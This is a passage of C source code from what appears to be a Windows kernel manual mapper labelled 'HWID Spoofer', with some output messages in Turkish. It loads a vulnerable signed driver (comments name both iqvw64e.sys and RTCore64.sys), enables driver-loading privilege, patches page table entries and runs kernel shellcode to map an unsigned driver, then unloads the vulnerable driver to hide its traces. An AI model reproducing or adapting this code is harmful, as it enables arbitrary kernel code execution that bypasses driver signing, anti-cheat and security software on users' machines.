    if (!ExecuteKernelShellcode(kernelBase, scratchAddr, shellcode, scOffset, resultAddr)) {
        if (pteModified) Intel_Memcpy(scratchPte, (ULONG64)&originalPte, 8);
        goto cleanup;
    }

    ULONG64 ntStatus = 0;
    Intel_Memcpy((ULONG64)&ntStatus, resultAddr, 8);

    /* restore PTE */
    if (pteModified) {
        Intel_Memcpy(scratchPte, (ULONG64)&originalPte, 8);
        printf("[+] PTE restored\n");
    }

    printf("[+] DriverEntry returned: 0x%08X\n", (unsigned)(ntStatus & 0xFFFFFFFF));

    if ((ntStatus & 0xFFFFFFFF) == 0) {
        printf("[+] DRIVER MAPPED SUCCESSFULLY\n");
        success = TRUE;
    } else {
        printf("[!] DriverEntry failed with status 0x%08X\n", (unsigned)(ntStatus & 0xFFFFFFFF));
    }

cleanup:
    if (fileBuffer)  free(fileBuffer);
    if (mappedImage) VirtualFree(mappedImage, 0, MEM_RELEASE);
    return success;
}

/* ================================================================== */
/*  MAIN                                                              */
/* ================================================================== */

int main(int argc, char *argv[])
{
    HMODULE ntdll;
    char intelPath[MAX_PATH];
    ULONG64 kernelBase;

    printf("\n");
    printf("============================================\n");
    printf("  HWID Spoofer — Kernel Manual Mapper\n");
    printf("  cut by lil bro\n");
    printf("============================================\n\n");

    if (argc < 2) {
        printf("Usage: mapper.exe <driver.sys>\n");
        printf("  iqvw64e.sys must be in the same folder\n");
        return 1;
    }

    /* resolve ntdll functions */
    ntdll = GetModuleHandleA("ntdll.dll");
    fnNtLoadDriver         = (pNtLoadDriver)GetProcAddress(ntdll, "NtLoadDriver");
    fnNtUnloadDriver       = (pNtUnloadDriver)GetProcAddress(ntdll, "NtUnloadDriver");
    fnRtlInitUnicodeString = (pRtlInitUnicodeString)GetProcAddress(ntdll, "RtlInitUnicodeString");
    fnRtlAdjustPrivilege   = (pRtlAdjustPrivilege)GetProcAddress(ntdll, "RtlAdjustPrivilege");

    if (!fnNtLoadDriver || !fnNtUnloadDriver || !fnRtlInitUnicodeString || !fnRtlAdjustPrivilege) {
        printf("[!] Cannot resolve ntdll functions\n");
        return 1;
    }

    /* enable SeLoadDriverPrivilege */
    if (!EnablePrivilege()) {
        printf("[!] Cannot enable driver loading privilege — run as admin\n");
        return 1;
    }
    printf("[+] SeLoadDriverPrivilege enabled\n");

    /* find kernel base */
    kernelBase = GetKernelBase();
    if (!kernelBase) {
        printf("[!] Cannot find kernel base address\n");
        return 1;
    }
    printf("[+] Kernel base: 0x%llX\n", (unsigned long long)kernelBase);

    /* build vuln driver path */
    char *lastSlash = strrchr(argv[0], '\\');
    if (lastSlash) {
        size_t dirLen = lastSlash - argv[0] + 1;
        memcpy(intelPath, argv[0], dirLen);
        intelPath[dirLen] = 0;
    } else {
        GetCurrentDirectoryA(MAX_PATH, intelPath);
        strcat_s(intelPath, MAX_PATH, "\\");
    }
    strcat_s(intelPath, MAX_PATH, VULN_DRIVER_FILE);

    /* check RTCore64 driver exists */
    if (GetFileAttributesA(intelPath) == INVALID_FILE_ATTRIBUTES) {
        printf("[!] %s bulunamadi: %s\n", VULN_DRIVER_FILE, intelPath);
        printf("[!] RTCore64.sys dosyasini mapper.exe ile ayni klasore koyun\n");
        return 1;
    }

    /* load RTCore64 driver */
    if (!LoadVulnDriver(intelPath)) {
        printf("[!] RTCore64 driver yuklenemedi\n");
        return 1;
    }

    /* map our driver */
    BOOL ok = MapDriverToKernel(argv[1], kernelBase);

    /* unload RTCore64 driver — clean all traces */
    UnloadVulnDriver();

    if (ok) {
        printf("\n[+] SPOOF DRIVER AKTIF — restart'a gerek yok\n");
        printf("[+] checker.bat ile kontrol edin\n");
    } else {
        printf("\n[!] Mapping basarisiz\n");
    }

    return ok ? 0 : 1;
}
